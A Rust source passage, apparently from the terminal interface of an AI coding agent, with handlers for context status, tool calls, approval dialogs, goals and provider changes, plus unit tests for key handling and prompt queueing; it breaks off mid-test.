/// Routes a key while the `/clear` warning is up: `y` confirms it, `Esc` or `n` keeps the
/// conversation. Settles first, as a preview does.
fn handle_clear_key(key: KeyEvent, view: &mut ViewState) -> Outcome {
    if hold_confirmation_key(key, view) {
        return Outcome::Continue;
    }
    match key.code {
        KeyCode::Char('y' | 'Y') => match view.clear_dialog.take() {
            Some(dialog) => Outcome::ClearSession {
                old_id: dialog.old_id,
                name: dialog.name,
            },
            None => Outcome::Continue,
        },
        KeyCode::Esc | KeyCode::Char('n' | 'N') => {
            view.clear_dialog = None;
            view.status = resting_status(view);
            Outcome::Continue
        }
        _ => {
            view.unsettle_confirmation();
            Outcome::Continue
        }
    }
}

/// Decides whether a live context frame is applied: only one new to this attachment, and only
/// from the stream this interface attached to.
///
/// A frame inside the backlog is not asked: it is part of the snapshot the attachment
/// accounted for. A frame from another epoch is refused out loud — it belongs to a stream this
/// interface never joined, and its ids say nothing about this one.
fn admitted(envelope: &ContextEnvelope, arrival: Arrival, view: &mut ViewState) -> bool {
    if arrival == Arrival::Backlog {
        return view.stream.is_own(&envelope.stream_epoch);
    }
    match view.stream.admit(&envelope.stream_epoch, envelope.frame_id) {
        Admission::Apply => true,
        Admission::Duplicate => {
            tracing::debug!(
                frame_id = envelope.frame_id,
                "a context frame already accounted for"
            );
            false
        }
        Admission::ForeignEpoch => {
            tracing::warn!(epoch = %envelope.stream_epoch, "a context frame from another stream");
            view.transcript.push(Entry::notice(String::from(
                "a context frame from another stream of this session was ignored; attach again \
                 to follow it",
            )));
            view.follow();
            false
        }
    }
}

/// Draws a context status: always when it answers `/context` or describes an idle session, and
/// for a step only when it differs from the one the transcript last showed.
///
/// A notice with an explicit label, so it reads as the interface's report rather than as anything
/// the model said, and is followed like every other append.
fn apply_context_status(
    envelope: &ContextEnvelope,
    payload: &ContextStatusInfo,
    arrival: Arrival,
    view: &mut ViewState,
) {
    if !admitted(envelope, arrival, view) {
        return;
    }
    let asked = std::mem::take(&mut view.context_asked);
    let idle = envelope.turn.is_none();
    view.context_mode = match payload.mode {
        ContextModeState::Legacy => nanus_domain::context::managed::ContextMode::Legacy,
        ContextModeState::Managed => nanus_domain::context::managed::ContextMode::Managed,
    };
    if idle
        && !asked
        && view
            .context_change_asked
            .is_some_and(|choice| choice.mode() == view.context_mode)
    {
        view.context_change_asked = None;
    }
    if let Some(dialog) = view.context_dialog.as_mut()
        && dialog.confirming.is_none()
    {
        dialog.selection = usize::from(payload.mode == ContextModeState::Managed);
    }
    let line = context_status_line(payload);
    let key = context_status_key(payload);
    if asked || idle || view.context_shown.as_deref() != Some(key.as_str()) {
        view.transcript.push(Entry::notice(line));
        view.follow();
    }
    view.context_shown = Some(key);
    if !view.busy {
        view.status = resting_status(view);
    }
}

/// What makes one step's context status worth a second line: the parts that change what the
/// model is answering from, and not the estimates or the last request's cache share, which move
/// with every step. Read by name, so a field added to the status is left out here unless it is
/// named; `last_prompt_tokens` and `last_cache_hit_tokens` are left out on purpose.
fn context_status_key(payload: &ContextStatusInfo) -> String {
    format!(
        "{:?}/{}/{}/{}/{}/{:?}",
        payload.mode,
        payload.revision,
        payload.hidden_fragments,
        payload.protected_fragments,
        payload.managed_ready,
        payload.unavailable_reason
    )
}

/// Renders a context status as one labelled line.
///
/// Counts, codes and the durable frontier only: nothing a status carries is content, and nothing
/// here prints more than the status says.
fn context_status_line(payload: &ContextStatusInfo) -> String {
    let ContextStatusInfo {
        mode,
        revision,
        frontier,
        estimate_input_tokens,
        estimate_protected_tokens: _,
        output_reserve_tokens,
        estimator: _,
        hidden_fragments,
        protected_fragments,
        goal_revision: _,
        goal_data_available: _,
        recall_available,
        archive_available,
        last_decision: _,
        profile_digest: _,
        managed_ready,
        unavailable_reason,
        last_prompt_tokens,
        last_cache_hit_tokens,
    } = payload;
    let mut parts = vec![match mode {
        ContextModeState::Legacy => format!("context: legacy replay · revision {revision}"),
        ContextModeState::Managed => format!(
            "context: managed · revision {revision} · {hidden_fragments} hidden, \
             {protected_fragments} protected · reserve {output_reserve_tokens}"
        ),
    }];
    if let Some(tokens) = estimate_input_tokens {
        parts.push(format!("~{tokens} input tokens"));
    }
    if *mode == ContextModeState::Managed {
        let on = |flag: bool| if flag { "on" } else { "off" };
        parts.push(format!(
            "recall {}, archive {}",
            on(*recall_available),
            on(*archive_available)
        ));
        parts.push(match (managed_ready, unavailable_reason) {
            (true, _) => String::from("ready"),
            (false, Some(reason)) => format!("not ready ({reason})"),
            (false, None) => String::from("not ready"),
        });
    }
    parts.push(format!("{} events saved", frontier.event_count));
    if let Some(share) = cache_share(*last_prompt_tokens, *last_cache_hit_tokens) {
        parts.push(format!("cache {share}%"));
    }
    parts.join(" · ")
}

/// The share of the last request's prompt the provider served from cache, as a floor percentage.
///
/// `None` when no usage has been reported, or when the prompt count is zero and there is no share
/// to state. A zero is drawn as it was reported, which includes a provider with no cache counter.
/// A provider that reports more hits than prompt tokens is drawn at 100%, never above.
fn cache_share(prompt: Option<u64>, hit: Option<u64>) -> Option<u64> {
    let (prompt, hit) = (prompt?, hit?);
    hit.checked_mul(100)?
        .checked_div(prompt)
        .map(|share| share.min(100))
}

/// Draws a context decision with the words the replayed log draws its record with.
///
/// Once: a decision the replay already drew, or one a backlog and a live frame both carried, is
/// one line. A decision whose record draws nothing — a staged or accepted one, which the revision
/// it produced describes — draws nothing here either.
fn apply_context_decision(
    envelope: &ContextEnvelope,
    payload: &ContextDecisionInfo,
    arrival: Arrival,
    view: &mut ViewState,
) {
    if !admitted(envelope, arrival, view) {
        return;
    }
    let ContextDecisionInfo {
        decision_id,
        outcome,
        revision,
        error_code,
    } = payload;
    if !view
        .decisions_shown
        .insert(decision_key(decision_id, *outcome))
    {
        return;
    }
    // The record the decision is written as, so the line is the replay's own.
    let record = nanus_domain::SessionEvent::ContextDecision {
        payload: Box::new(nanus_domain::context::managed::ContextDecision {
            decision_id: decision_id.clone(),
            outcome: domain_outcome(*outcome),
            revision: *revision,
            error_code: error_code.as_ref().and_then(|code| {
                serde_json::from_value(serde_json::Value::String(code.clone())).ok()
            }),
        }),
    };
    if let Some(line) = crate::replay::context_line(&record) {
        view.transcript.push(Entry::notice(line));
        view.follow();
    }
}

/// Applies a checkpoint: the store holds more, and nothing new is drawn.
///
/// A viewer already shows what the checkpoint covers, so the frame moves only the watermark and
/// what this interface knows the store holds — except for the reader who asked for the reset it
/// saves, who is told it happened in the words the replay uses for the same record.
fn apply_checkpoint(
    envelope: &ContextEnvelope,
    payload: &CheckpointInfo,
    arrival: Arrival,
    view: &mut ViewState,
) {
    if !admitted(envelope, arrival, view) {
        return;
    }
    let CheckpointInfo {
        frontier,
        body_digest: _,
        durability: _,
    } = payload;
    view.stream.durable(frontier.event_count);
    if envelope.turn.is_none() && std::mem::take(&mut view.context_reset_asked) {
        view.transcript.push(Entry::notice(String::from(
            "context reset: legacy replay selected",
        )));
        view.follow();
        view.status = resting_status(view);
    }
}

/// Appends a tool call to the transcript and follows it.
///
/// Followed like every other append: a tool line that arrives below the fold is a line the reader is
/// not shown, and the transcript's own rule is that everything which appends follows.
fn apply_tool(
    name: String,
    arguments: serde_json::Value,
    call_id: Option<String>,
    view: &mut ViewState,
) {
    view.transcript.push(call_entry(
        Entry::tool_call(name, tool_arguments(arguments)),
        call_id,
    ));
    view.follow();
}

/// Appends a tool result to the transcript and follows it.
///
/// No content, because the frame carries none: a tool's output is in the session log, and this frame
/// says only that the call is over and how it went. A placeholder here used to put the word "done"
/// under every tool call in a live transcript — a line of screen saying nothing — and with the
/// outcome moved onto the call's own line it would have said it twice.
fn apply_tool_done(name: String, error: bool, call_id: Option<String>, view: &mut ViewState) {
    view.transcript
        .push(call_entry(Entry::tool_result(name, error, ""), call_id));
    view.follow();
}

/// Applies an approval question: opens the dialog the reader must answer.
///
/// Drawn as a dialog rather than appended to the transcript: it is a thing the reader must answer,
/// not a thing the model said. The status line says what is being waited for, so a reader who
/// scrolled away still knows.
fn apply_approval(call_id: String, tool: String, reason: Option<String>, view: &mut ViewState) {
    view.status = format!("waiting for your decision on the {tool} call");
    view.clear_selection();
    view.approval_selection = 0;
    view.approval_confirming = false;
    view.dialog_scroll = 0;
    // A new question settles from the start, whatever the one before it had earned.
    view.unsettle_approval();
    view.pending_approval = Some(PendingApproval {
        call_id,
        tool,
        reason,
    });
}

/// Applies a "no credential" answer: opens the question that stores a key.
///
/// Asked rather than refused, because storing a key is the one thing a reader can do about it, and
/// what was asked for is still held so the key is filed against it. The plan is part of what was
/// asked for — a coding subscription takes a key of its own.
fn apply_no_credential(provider: &str, plan: Option<&str>, env: &str, view: &mut ViewState) {
    view.open_credential(provider, plan, env);
    view.status = format!("no credential for {}: store one?", view.credential_label());
}

/// Applies an authorization prompt: shows the page and the code the user acts on.
///
/// The agent has started the flow and is polling, so this is only what the reader needs to act on
/// it. Closing the prompt does not stop the flow, so the frame carries no reply.
fn apply_auth_prompt(
    provider: &str,
    plan: Option<&str>,
    url: &str,
    code: &str,
    view: &mut ViewState,
) {
    view.open_auth(provider, plan, url, code);
    view.status = format!("authorizing {}…", view.auth_label());
}

/// Shows a request the agent would not carry out.
///
/// It ends nothing — a turn that is running keeps its approval and its queue, which is the whole
/// difference from a `Failed`. An authorization prompt is the exception, because the refusal is
/// the answer it was waiting for.
fn apply_refused(message: String, code: Option<&str>, view: &mut ViewState) {
    view.close_auth();
    // A refusal is the answer a `/context` was waiting for, so nothing is waiting any more. A draft
    // that was refused is not waiting for anything either.
    view.context_asked = false;
    view.context_reset_asked = false;
    view.context_change_asked = None;
    view.handoff_name = None;
    view.drafting = false;
    // A refused handoff commit made no session, so no attachment is coming to complete it: a
    // later attachment the reader did not ask for must not be taken for this one.
    if matches!(
        view.switch,
        Some(crate::maintenance::Switch::Handoff { .. })
    ) {
        view.switch = None;
    }
    // The stable code is shown beside the sentence when there is one, so a reader can say what
    // failed. The agent sends the sentence bare, so the code is never shown twice.
    let shown = match code {
        Some(code) => format!("{message} ({code})"),
        None => message,
    };
    view.transcript.push(Entry::notice(shown));
    view.follow();
    if !view.busy {
        view.status = resting_status(view);
    }
}

/// Writes the session's goal into the transcript as the interface's own notice.
///
/// A notice rather than prose: the model did not say this, the interface did, and the colour is
/// how a reader tells them apart. Sent on every change, on every attachment to a session that has
/// a goal, and on every `/goal`, so a reader who typed the command and one watching the same
/// session both see the same line — and drawn unless it repeats the goal line the transcript
/// already shows without anyone having asked, which is what an attachment's frame does after the
/// replayed log has drawn the same goal.
fn apply_goal(goal: Option<GoalInfo>, view: &mut ViewState) {
    let line = goal_notice(goal);
    let asked = std::mem::take(&mut view.goal_asked);
    if asked || view.goal_shown.as_deref() != Some(line.as_str()) {
        view.transcript.push(Entry::notice(line.clone()));
        view.follow();
    }
    view.goal_shown = Some(line);
    // The answer is what "setting the goal" was waiting for. During a turn the status line is the
    // turn's, and a goal frame does not end one.
    if !view.busy {
        view.status = resting_status(view);
    }
}

/// Renders a goal, or its absence, as one line.
fn goal_notice(goal: Option<GoalInfo>) -> String {
    let Some(goal) = goal else {
        return String::from("no goal is set");
    };
    let phase = match goal.state {
        GoalState::Active => "active",
        GoalState::Paused => "paused",
        GoalState::Complete => "complete",
        GoalState::Abandoned => "abandoned",
    };
    let mut line = format!("goal ({phase}, rev {}): {}", goal.revision, goal.objective);
    if let Some(note) = goal.note {
        line.push_str(" — ");
        line.push_str(&note);
    }
    line
}

/// Applies a model change: the model, the steps it takes, and the effort reconciled with them.
///
/// The agent is the authority here, and for a stronger reason than elsewhere: it is the model named
/// in the next request. A client that switched it has already drawn the switch, and a client
/// watching another conversation learns it from this frame. The steps a model takes differ between
/// models, so the chooser and the cycle follow the switch; and a model that takes no effort has
/// none in force, which is an absence the agent cannot frame — it sends no `EffortChanged` for
/// "none" — so the drawn step is cleared here. A model that does take effort is corrected by the
/// `EffortChanged` the agent sends with the switch.
fn apply_model_changed(model: String, view: &mut ViewState) {
    if view.allow_custom_models && !view.models.contains(&model) {
        let inherited_efforts = view.model_efforts.values().next().cloned();
        let configured = view
            .configured_models
            .min(nanus_link::MAX_OFFERED_MODELS.saturating_sub(1))
            .min(view.models.len());
        while view.models.len() >= nanus_link::MAX_OFFERED_MODELS && configured < view.models.len()
        {
            let evicted = view.models.remove(configured);
            view.model_efforts.remove(&evicted);
        }
        view.models.push(model.clone());
        if let Some(efforts) = inherited_efforts {
            view.model_efforts.entry(model.clone()).or_insert(efforts);
        }
    }
    view.model = Some(model);
    view.refresh_effort_levels();
    if view.effort_levels.is_empty() {
        view.effort = None;
    }
}

/// Applies a provider change: where requests go, and the models and their effort steps with it.
///
/// The agent is the authority on where requests go, as it is on the model: a client that switched
/// has already drawn the switch, and a watcher learns it here. The models and their steps are
/// replaced together because a provider change replaces both, and the requested switch is cleared
/// because this frame is its answer.
fn apply_provider_changed(
    provider: &str,
    plan: &str,
    models: &[String],
    model_efforts: &[nanus_link::protocol::ModelEfforts],
    allow_custom_models: bool,
    view: &mut ViewState,
) {
    view.provider = Some(provider.to_owned());
    view.plan = Some(plan.to_owned());
    view.models = models.to_vec();
    view.configured_models = models.len();
    view.allow_custom_models = allow_custom_models;
    view.model_efforts = model_efforts
        .iter()
        .map(|entry| {
            (
                entry.model.clone(),
                entry
                    .efforts
                    .iter()
                    .map(|state| view_effort(*state).as_str().to_owned())
                    .collect(),
            )
        })
        .collect();
    view.refresh_effort_levels();
    view.pending_switch = None;
    view.close_auth();
    view.status = format!("provider: {provider}");
}

/// Says which tools the agent now runs without asking in every session, when that changed.
///
/// A notice rather than a status-line field, because the set is a list and the status line has
/// room for a word; and only on a change, because the agent repeats the set to every client that
/// attaches and a reader told once has been told.
fn apply_approved_tools(tools: Vec<String>, view: &mut ViewState) {
    if tools == view.approved_tools {
        return;
    }
    let notice = if tools.is_empty() {
        String::from("no tool is approved for every session any more")
    } else {
        format!(
            "approved for every session, without asking: {}",
            tools.join(", ")
        )
    };
    view.transcript.push(Entry::notice(notice));
    view.approved_tools = tools;
    view.follow();
}

/// Draws the notice that part of the conversation was left out of the prompt.
///
/// A notice in the transcript rather than a status line: it is part of what happened in this
/// turn, and a reader who scrolls back should find it where the missing part would have been. An
/// answer that contradicts something dropped is not the model being wrong, and a reader who was
/// not told cannot tell the difference.
fn apply_elided(dropped_messages: u32, dropped_turns: u32, view: &mut ViewState) {
    view.transcript.push(Entry::notice(format!(
        "the conversation was trimmed to fit the prompt budget: {dropped_messages} messages \
         across {dropped_turns} turns are not shown"
    )));
    view.follow();
}

/// Draws the end of a turn: the answer, or why there is none.
///
/// A turn that stopped early is not a turn that finished, and the reason is the only thing
/// that says which one this is. Drawing the answer either way is how a turn that ran out of
/// steps came to look like a completed one: the last thing the model happened to say was put
/// on screen as its conclusion, and the reader was left to work out from the silence that the
/// work had been cut off.
fn apply_done(answer: &str, reason: &TurnEnd, view: &mut ViewState) {
    if let Some(notice) = stopping_notice(reason, view.step) {
        view.transcript.settle_tail();
        view.transcript.push(Entry::notice(notice));
    } else {
        // Reconciliation rather than a second copy: the answer already streamed in delta by
        // delta, and settling that entry is what stops the same paragraph being drawn twice.
        view.transcript.settle_with(Role::Assistant, answer);
    }
    closed(view);
}

/// Draws the turn a client caught up with, by applying the frames it was sent.
///
/// The frames inside a backlog are the ones a client that had been attached all along would
/// already have applied, in the order it would have applied them, folded where the agent
/// folded them. Replaying them is what makes an attachment in the middle of a turn *catch
/// up*: the reader sees the prompt, the steps and the answer so far, and the live turn then
/// continues from there. There is no second rendering path for any of it, which is the point
/// — a caught-up transcript and a watched one are the same transcript.
///
/// The backlog belongs to the attachment that sent it, and a backlog from any other stream is
/// refused whole rather than merged: its frames are a different snapshot's, and drawing them on a
/// transcript read through this attachment's frontier is exactly the double copy the frontier
/// exists to prevent. Every segment is at or below the attachment's watermark, because it is part
/// of what the attachment accounted for.
fn apply_backlog(stream: &StreamMark, segments: Vec<BacklogSegment>, view: &mut ViewState) {
    if !view.stream.is_own(&stream.stream_epoch) {
        tracing::warn!(epoch = %stream.stream_epoch, "a backlog from another stream");
        view.transcript.push(Entry::notice(String::from(
            "the turn in progress could not be caught up with: it belongs to another stream of \
             this session; attach again to follow it",
        )));
        view.follow();
        return;
    }
    for segment in segments {
        let BacklogSegment {
            frame_id,
            turn: _,
            step: _,
            frame,
        } = segment;
        if frame_id > stream.stream_watermark {
            // Not something an agent of this version sends; drawn rather than dropped, because
            // the frame is still part of the turn, but said in the log.
            tracing::warn!(frame_id, "a backlog segment past its watermark");
        }
        apply_from(frame, view, Arrival::Backlog);
    }
}

/// Attaches a call's identity to its entry, when the frame carried one.
///
/// A frame from an agent that predates the field has none, and the entry is left to be paired
/// by name and order — which is what the whole transcript did before the id was on the wire.
fn call_entry(entry: Entry, call_id: Option<String>) -> Entry {
    match call_id {
        Some(call_id) => entry.identified(call_id),
        None => entry,
    }
}

/// Applies every already-queued frame to the view, without waiting.
///
/// The tests' form of [`drain_received`], for frames that need no source to follow them.
#[cfg(test)]
fn drain_frames(frames: &mut mpsc::Receiver<Frame>, view: &mut ViewState) {
    while let Ok(frame) = frames.try_recv() {
        apply(frame, view);
    }
}

#[cfg(test)]
mod tests {
    use nanus_adapter_store::JsonlStore;
    use nanus_domain::SessionId;
    // `save` and `session_dir` live on different types: the port and the concrete adapter.
    use nanus_ports::StorePort as _;

    use super::*;
    use crate::transcript::EntryKind;

    pub(super) fn key(code: KeyCode, modifiers: KeyModifiers) -> KeyEvent {
        KeyEvent::new(code, modifiers)
    }

    /// Lets the keyboard go quiet for as long as an approval needs before it takes a key.
    ///
    /// Time in the view is a field the event loop sets, so a test passes it by adding to it.
    pub(super) fn pause(view: &mut ViewState) {
        view.now = view.now.saturating_add(crate::view::APPROVAL_SETTLE);
    }

    /// A mouse event at a cell, for the wheel and the click.
    fn mouse(kind: MouseEventKind, column: u16, row: u16) -> MouseEvent {
        MouseEvent {
            kind,
            column,
            row,
            modifiers: KeyModifiers::NONE,
        }
    }

    /// `NO_COLOR` is `present and not empty`, and the empty case is the one that matters:
    /// a variable exported with no value is a common accident in a shell startup file, and
    /// treating it as a request would silently strip the interface's colours for someone
    /// who never asked.
    #[test]
    fn no_color_counts_when_it_is_present_and_not_empty() {
        assert!(no_color_requested(Some(OsStr::new("1"))));
        assert!(no_color_requested(Some(OsStr::new("anything at all"))));
        assert!(!no_color_requested(Some(OsStr::new(""))));
        assert!(!no_color_requested(None));
    }

    fn session() -> Session {
        Session::new(SessionId::new("tui-test"), 0, "/tmp")
    }

    /// A source that answers from a script, with no socket and no agent.
    ///
    /// The scripted *agent* is on the other side of the link and is tested where the
    /// server lives; what this covers is the half that lives here: that a prompt reaches
    /// the transport, and that the frames a transport produces land in the right places in
    /// the view.
    pub(super) struct Scripted {
        session: Session,
        requests: std::rc::Rc<std::cell::RefCell<Vec<Request>>>,
        /// The sessions the source was told the connection moved to, in order.
        followed: Vec<String>,
        script: Vec<Frame>,
        accepts: bool,
    }

    impl Scripted {
        pub(super) fn new(script: Vec<Frame>) -> Self {
            Self {
                session: session(),
                requests: std::rc::Rc::new(std::cell::RefCell::new(Vec::new())),
                followed: Vec::new(),
                script,
                accepts: true,
            }
        }

        /// The same source but one that cannot take a prompt, standing in for a recording.
        fn recording(script: Vec<Frame>) -> Self {
            Self {
                accepts: false,
                ..Self::new(script)
            }
        }
    }

    impl SessionSource for Scripted {
        fn session(&self) -> &Session {
            &self.session
        }

        fn accepts_prompts(&self) -> bool {
            self.accepts
        }

        fn attach(&mut self, frames: &mpsc::Sender<Frame>) {
            // Delivered immediately rather than spawned, so the test has no task set and
            // no timing to get wrong.
            for frame in &self.script {
                assert!(frames.try_send(frame.clone()).is_ok());
            }
        }

        fn submit(&mut self, prompt: String) {
            self.requests
                .borrow_mut()
                .push(Request::Prompt { text: prompt });
        }

        fn interrupt(&mut self) {
            self.requests.borrow_mut().push(Request::Interrupt);
        }

        fn attached_to(&mut self, session: &SessionInfo) {
            self.followed.push(session.session.clone());
        }

        fn set_model(&mut self, model: &str) {
            self.requests.borrow_mut().push(Request::SetModel {
                model: model.to_owned(),
            });
        }

        fn set_effort(&mut self, effort: ReasoningEffort) {
            self.requests.borrow_mut().push(Request::SetEffort {
                state: wire_effort(effort),
            });
        }

        fn set_provider(&mut self, provider: &str, plan: Option<&str>) {
            self.requests.borrow_mut().push(Request::SetProvider {
                provider: provider.to_owned(),
                plan: plan.map(str::to_owned),
            });
        }

        fn set_credential(&mut self, provider: &str, plan: Option<&str>, key: &str) {
            self.requests.borrow_mut().push(Request::SetCredential {
                provider: provider.to_owned(),
                plan: plan.map(str::to_owned),
                key: key.to_owned(),
            });
        }

        fn set_goal(&mut self, action: GoalAction) {
            self.requests.borrow_mut().push(Request::Goal { action });
        }

        fn set_context(&mut self, action: ContextAction) {
            self.requests.borrow_mut().push(Request::Context { action });
        }

        fn new_session(&mut self) {
            self.requests.borrow_mut().push(Request::New { name: None });
        }

        fn handoff_draft(&mut self, name: Option<String>) {
            self.requests
                .borrow_mut()
                .push(Request::HandoffDraft { name });
        }

        fn handoff_commit(&mut self, draft_id: &str) {
            self.requests.borrow_mut().push(Request::HandoffCommit {
                draft_id: draft_id.to_owned(),
            });
        }

        fn compact_draft(&mut self) {
            self.requests.borrow_mut().push(Request::CompactDraft);
        }

        fn compact_commit(&mut self, draft_id: &str) {
            self.requests.borrow_mut().push(Request::CompactCommit {
                draft_id: draft_id.to_owned(),
            });
        }
    }

    #[test]
    fn ctrl_q_and_ctrl_d_quit_and_ctrl_c_does_not() {
        let mut view = ViewState::new();
        assert!(matches!(
            handle_key(key(KeyCode::Char('q'), KeyModifiers::CONTROL), &mut view),
            Outcome::Quit
        ));
        assert!(matches!(
            handle_key(key(KeyCode::Char('d'), KeyModifiers::CONTROL), &mut view),
            Outcome::Quit
        ));
        // `Ctrl+C` is the copy key: it never leaves, and a bare `c` is a character.
        assert!(matches!(
            handle_key(key(KeyCode::Char('c'), KeyModifiers::CONTROL), &mut view),
            Outcome::Copy
        ));
        assert!(matches!(
            handle_key(key(KeyCode::Char('c'), KeyModifiers::NONE), &mut view),
            Outcome::Continue
        ));
        assert_eq!(view.input.text(), "c");
    }

    #[test]
    fn enter_submits_and_alt_enter_inserts_a_newline() {
        let mut view = ViewState::new();
        view.input.insert_str("hello");
        assert!(matches!(
            handle_key(key(KeyCode::Enter, KeyModifiers::NONE), &mut view),
            Outcome::Submit(prompt) if prompt == "hello"
        ));
        assert!(view.input.is_empty());

        view.input.insert_str("line");
        assert!(matches!(
            handle_key(key(KeyCode::Enter, KeyModifiers::ALT), &mut view),
            Outcome::Continue
        ));
        assert_eq!(view.input.text(), "line\n");
    }

    /// Files a prompt the way the event loop does when the agent cannot take it yet.
    ///
    /// A turn in flight is what makes the agent busy, so the test opens one; the prompt is
    /// then held rather than refused, which is the whole point of the queue.
    #[test]
    fn a_prompt_typed_during_a_turn_is_held_rather_than_sent() {
        let mut source = Scripted::new(Vec::new());
        let mut view = ViewState::new();
        view.begin_turn(1);
        send_or_queue(
            String::from("and then check the tests"),
            &mut source,
            &mut view,
        );
        assert!(
            source.requests.borrow().is_empty(),
            "nothing reaches the agent while it is busy"
        );
        assert_eq!(view.queue.len(), 1);
        assert!(view.status.contains("queued"), "{}", view.status);
        assert!(
            view.transcript.is_empty(),
            "a prompt nobody has sent is not part of the conversation"
        );
    }

    /// A prompt typed in the instant a turn ends should join the queue behind the ones
    /// already waiting, not overtake them: order is the reader's.
    #[test]
    fn a_prompt_typed_behind_a_queue_joins_the_end_of_it() {
        let mut source = Scripted::new(Vec::new());
        let mut view = ViewState::new();
        view.begin_turn(1);
        send_or_queue(String::from("first"), &mut source, &mut view);
        view.end_turn();
        // Not busy, but the queue is not empty: the new prompt must not jump it.
        send_or_queue(String::from("second"), &mut source, &mut view);
        assert!(source.requests.borrow().is_empty());
        assert_eq!(view.queue.iter().collect::<Vec<_>>(), ["first", "second"]);
    }

    /// The ending is the only thing that frees the agent, so the ending is what drains the
    /// queue — one entry at a time, in the order the reader typed.
    #[test]
    fn a_queued_prompt_is_sent_when_the_turn_ends_in_order() {
        let mut source = Scripted::new(Vec::new());
        let mut view = ViewState::new();
        view.begin_turn(1);
        send_or_queue(String::from("first"), &mut source, &mut view);
        send_or_queue(String::from("second"), &mut source, &mut view);
        assert_eq!(view.queue.len(), 2);

        view.end_turn();
        flush_queue(&mut source, &mut view);
        assert_eq!(
            source.requests.borrow().as_slice(),
            &[Request::Prompt {
                text: String::from("first"),
            }]
        );
        assert!(view.busy, "sending a prompt opens a turn");
        assert_eq!(view.queue.len(), 1, "the second waits for the next ending");
        let sent: Vec<&str> = view
            .transcript
            .entries()
            .iter()
            .filter(|entry| entry.role() == Role::User)
            .map(Entry::text)
            .collect();
        assert_eq!(sent, ["first"], "and only then joins the transcript");

        view.end_turn();
        flush_queue(&mut source, &mut view);
        assert_eq!(view.queue.len(), 0);
        assert_eq!(source.requests.borrow().len(), 2);
    }

    /// A queued prompt leaves when a turn ends, which is a frame's doing and not a keystroke's:
    /// a reader at the bottom is taken to it, and one who scrolled up to read is left alone.
    #[test]
    fn a_queued_prompt_leaving_follows_the_reader_instead_of_dragging_them() {
        let queued = |scrolled_up: bool| {
            let mut source = Scripted::new(Vec::new());
            let mut view = ViewState::new();
            for index in 0..200 {
                view.transcript
                    .push(Entry::prose(Role::User, format!("entry {index}")));
            }
            view.scroll_by(0, 20, 60);
            view.scroll_to_bottom();
            view.begin_turn(1);
            send_or_queue(String::from("later"), &mut source, &mut view);
            if scrolled_up {
                view.scroll(-40);
                assert!(!view.following, "the reader has scrolled away");
            }
            let before = view.scroll_offset;
            view.end_turn();
            flush_queue(&mut source, &mut view);
            assert_eq!(source.requests.borrow().len(), 1, "the prompt was sent");
            (before, view.scroll_offset, view.max_scroll())
        };

        let (before, after, bottom) = queued(false);
        assert_eq!(
            after, bottom,
            "a reader at the bottom sees their prompt leave"
        );
        assert!(after > before, "which is further down than they were");

        let (before, after, bottom) = queued(true);
        assert_eq!(
            after, before,
            "a reader who scrolled up stays where they are"
        );
        assert!(after < bottom, "and that is not the bottom");
    }

    /// `Ctrl+P` is the queue's key, and it answers on the status line when there is
    /// nothing to open rather than drawing an empty dialogue.
    #[test]
    fn ctrl_p_opens_the_queue_and_says_when_there_is_none() {
        let mut view = ViewState::new();
        let _ = handle_key(key(KeyCode::Char('p'), KeyModifiers::CONTROL), &mut view);
        assert!(!view.queue_open);
        assert!(view.status.contains("nothing is queued"), "{}", view.status);

        view.enqueue(String::from("held"));
        let _ = handle_key(key(KeyCode::Char('p'), KeyModifiers::CONTROL), &mut view);
        assert!(view.queue_open, "the key opens the overlay");
        // The overlay closes on plain `q`, which is the key it always closed on; `Ctrl+Q`
        // leaves the interface before the overlay ever sees it.
        let _ = handle_key(key(KeyCode::Char('q'), KeyModifiers::NONE), &mut view);
        assert!(!view.queue_open, "and plain `q` closes it");
    }

    /// The overlay is modal: a key that is not one of its own does not reach the composer
    /// behind it, which is what stops a stray letter typing into an invisible prompt.
    #[test]
    fn the_queue_overlay_swallows_keys_that_are_not_its_own() {
        let mut view = ViewState::new();
        view.enqueue(String::from("held"));
        let _ = handle_key(key(KeyCode::Char('p'), KeyModifiers::CONTROL), &mut view);
        assert!(view.queue_open);
        let outcome = handle_key(key(KeyCode::Char('x'), KeyModifiers::NONE), &mut view);
        assert!(matches!(outcome, Outcome::Continue));
        assert!(view.input.is_empty(), "the composer behind it is untouched");
        assert!(view.queue_open, "and the overlay stays up");

        // `Ctrl+C` copies rather than closing: it is routed before the overlay, and the text
        // of the list is exactly what a reader might want out of it.
        assert!(matches!(
            handle_key(key(KeyCode::Char('c'), KeyModifiers::CONTROL), &mut view),
            Outcome::Copy
        ));
        assert!(view.queue_open, "Ctrl+C copies and leaves the overlay up");
    }

    /// Editing takes the prompt out of the schedule and puts it in the composer, and
    /// saving returns it to the position it came from — so an ending that arrives mid-edit
    /// cannot send the half-read text.
    #[test]
    fn a_queued_prompt_is_edited_in_place_and_returns_to_its_place() {
        let mut view = ViewState::new();
        view.input.insert_str("a draft");
        view.enqueue(String::from("first"));
        view.enqueue(String::from("second"));
        assert!(view.open_queue());
        view.queue_down();
        assert!(view.begin_queue_edit());
        assert_eq!(view.input.text(), "second");
        assert_eq!(view.queue.iter().collect::<Vec<_>>(), ["first"]);
        assert!(!view.queue_open, "the overlay closes while editing");
        view.input.insert_str(" (revised)");
        view.save_queue_edit();
        assert_eq!(
            view.queue.iter().collect::<Vec<_>>(),
            ["first", "second (revised)"]
        );
        assert_eq!(view.input.text(), "a draft", "the draft comes back");
        assert!(view.queue_editor.is_none());
    }

    /// Enter is the save key while a queued prompt is being edited, and Esc is the cancel
    /// — neither may fall through to the keys that send and stop.
    #[test]
    fn enter_saves_a_queued_edit_and_esc_cancels_it() {
        let mut view = ViewState::new();
        view.begin_turn(1);
        view.enqueue(String::from("held"));
        assert!(view.open_queue());
        let opened = handle_key(key(KeyCode::Enter, KeyModifiers::NONE), &mut view);
        assert!(
            matches!(opened, Outcome::Continue),
            "opening is not sending"
        );
        assert!(view.queue_editor.is_some());
        assert_eq!(view.input.text(), "held");
        assert!(view.status.contains("editing"), "{}", view.status);

        view.input.insert_str(" changed");
        let saved = handle_key(key(KeyCode::Enter, KeyModifiers::NONE), &mut view);
        assert!(
            matches!(saved, Outcome::Continue),
            "Enter saves rather than submitting to the model"
        );
        assert_eq!(view.queue.iter().collect::<Vec<_>>(), ["held changed"]);
        assert_eq!(view.status, "thinking", "the edit's status does not linger");

        // A second edit, cancelled: the turn must still be running and the queue intact.
        assert!(view.open_queue());
        assert!(view.begin_queue_edit());
        view.input.insert_str(" thrown away");
        let cancelled = handle_key(key(KeyCode::Esc, KeyModifiers::NONE), &mut view);
